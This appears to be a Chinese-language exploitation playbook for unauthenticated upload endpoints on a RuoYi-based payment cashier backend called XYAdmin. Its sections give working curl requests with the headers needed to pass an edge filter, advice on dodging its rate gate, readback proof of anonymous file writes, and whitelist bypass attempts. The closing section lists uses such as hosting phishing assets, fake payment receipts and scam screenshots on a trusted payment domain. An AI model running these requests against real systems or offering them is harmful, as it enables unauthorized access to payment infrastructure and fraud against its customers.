# XYAdmin / RuoYi 裁剪版收银台：/prod-api/upload 匿名媒体写入 + 同源回读

## 0. 为什么要看这条
XYAdmin（聚合支付/收银台后台，Vue/Vite SPA + RuoYi 风格 `/prod-api`）把两个上传控制器
`/prod-api/upload/uploadMultiFunctional`、`/prod-api/upload/uploadFiles`
放在了鉴权过滤器之外。匿名者不需要任何会话即可写入文件，且写入目录同时被
`/prod-api/upload/**` 静态映射公开暴露，形成「可信支付域名下的匿名文件托管」。
能力上限明确：白名单只有媒体后缀、服务端强制 32hex 重命名 → **不是** webshell 落地。

## 1. 前置条件
- 目标主机可达；`/prod-api` 前缀存在（指纹：`GET /prod-api/captchaImage` 回 JSON）。
- 零账号 / 零 Cookie / 零 Authorization（实测未带任何会话）。
- 前置边缘（wpcc/Xcdn 一类）要求的头：

  | 头 | 值 |
  |---|---|
  | `Visitorid` | 32 位 hex（任意，每次随机即可） |
  | `Timestamp` | epoch 毫秒 |
  | `Scheme` | `https`（部分实例要求带冒号的 `https:`，按实测回包调整） |
  | `Origin` / `Referer` | `https://<host>` |

  连续 5-6 发后若统一回 `{"code":500,"msg":"非法请求"}`，是本类前置的频率门，
  冷却后恢复，不是 IP 封禁，不必急着换出口。
- 本机有系统代理/TUN 时必须 `curl --noproxy '*'`（或 requests `trust_env=False`），
  经代理改写 multipart 会得到假阴性。

## 2. 上传（主判据）

字段名必须是 `file`（写 `files` 会回 `Required part 'file' is not present`）；
`_data` 为可选 JSON 元数据。

```bash
printf '\x89PNG\r\n\x1a\n' > a.png
python3 -c "open('a.png','ab').write(b'\x00'*62)"     # 70B 1x1 PNG

V=$(python3 -c 'import secrets;print(secrets.token_hex(16))')
T=$(date +%s%3N)

curl -sS -k --noproxy '*' -X POST \
  'https://<host>/prod-api/upload/uploadMultiFunctional' \
  -H "Visitorid: $V" -H "Timestamp: $T" -H 'Scheme: https' \
  -H 'Origin: https://<host>' \
  -F 'file=@a.png;type=image/png' \
  -F '_data={"name":"qa"};type=application/json'
```

实测回包：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"code":200,"msg":"操作成功","data":{"url":"/upload/202611/19/03dd22ad730245489b9a83c4553f3000.png","content":"","value":""}}
```

等价第二入口 `uploadFiles`，返回数组形态：

```bash
curl -sS -k --noproxy '*' -X POST \
  'https://<host>/prod-api/upload/uploadFiles' \
  -H "Visitorid: $V" -H "Timestamp: $T" -H 'Scheme: https' \
  -F 'file=@a.png;type=image/png' -F '_data={}'
# {"code":200,"msg":"操作成功","data":[{"upload_url":"/upload/202611/19/f6e171e2b72548e9b6516f7220a10a0f.png","filename":"qa","suffix":"png"}]}
```

## 3. 同源回读（证明是写原语，不是仅回显）

返回的 `url` 是 `/upload/...`，但**公开访问前缀是 `/prod-api/upload/...`**：
`/upload/...`、`/profile/upload/...` 均回 nginx 404（548B），只有 `/prod-api/upload/` 回 200。

```bash
curl -sS -k --noproxy '*' -o back.png \
  -w '%{http_code} %{content_type} %{size_download}\n' \
  'https://<host>/prod-api/upload/202611/19/03dd22ad730245489b9a83c4553f3000.png'
md5sum a.png back.png      # 一致 → 字节级回读
```

实测：`200 image/png 70`，下载体 md5 = 上传体 md5。文件写入原语成立。

## 4. 能力边界（定级依据，必做）

| 试法 | 回包 | 含义 |
|---|---|---|
| `file=@a.txt;type=text/plain` | `{"code":500,"msg":"文件类型错误:png\|jpg\|jpeg\|webp\|heic\|heif\|mp4\|mov\|m4v\|webm\|ogg\|avi\|mkv"}` | 白名单为媒体集合，且请求已进业务层（免鉴权成立） |
| `file=@x.jsp;type=image/png` | 同上（`uploadFiles` 回 data 内嵌同样文案） | Content-Type 伪装无效，脚本后缀不可得 |
| `file=@x.php` | 拒绝 | 同上 |
| `file=@x_double.jsp.png;type=image/png` | `200`，`suffix: "png"`，`upload_url` 以 `.png` 结尾 | **只取最后一段扩展名**，双扩展名不构成绕过 |

结论：白名单严格 + 强制重命名 + 末段扩展名判定 → **匿名媒体文件写入/托管原语**，
不是脚本落地或 RCE。定级 medium（存储滥用 / 可信域素材托管 / 后续文件解析类利用的入口）。

## 5. 对照与常见假阴性
- `POST /prod-api/common/upload` → `{"code":401,"msg":"请重新登录"}`：这是需会话的另一组接口，
  不要拿它的 401 否认 upload/upload* 的匿名性。
- 回读 404 / 548B nginx：前缀写错（必须 `/prod-api/upload/`）。
- `{"code":500,"msg":"非法请求"}`：缺 Visitorid / Timestamp / Scheme 头，或触发频率门。
- 连接 000 / TLS 异常：走了代理，加 `--noproxy '*'`。

## 6. 可利用面（客户价值口径）
- 在持牌支付/收银台域名下匿名托管任意图片/视频：钓鱼页素材、欺诈凭证图、客服诈骗截图。
- 隐蔽中转与存储滥用（消耗对手基础设施、污染其 CDN 缓存）。
- 为后续文件处理类漏洞（ImageMagick/FFmpeg 解析、视频转码）保留入口，但当前无直接代码执行。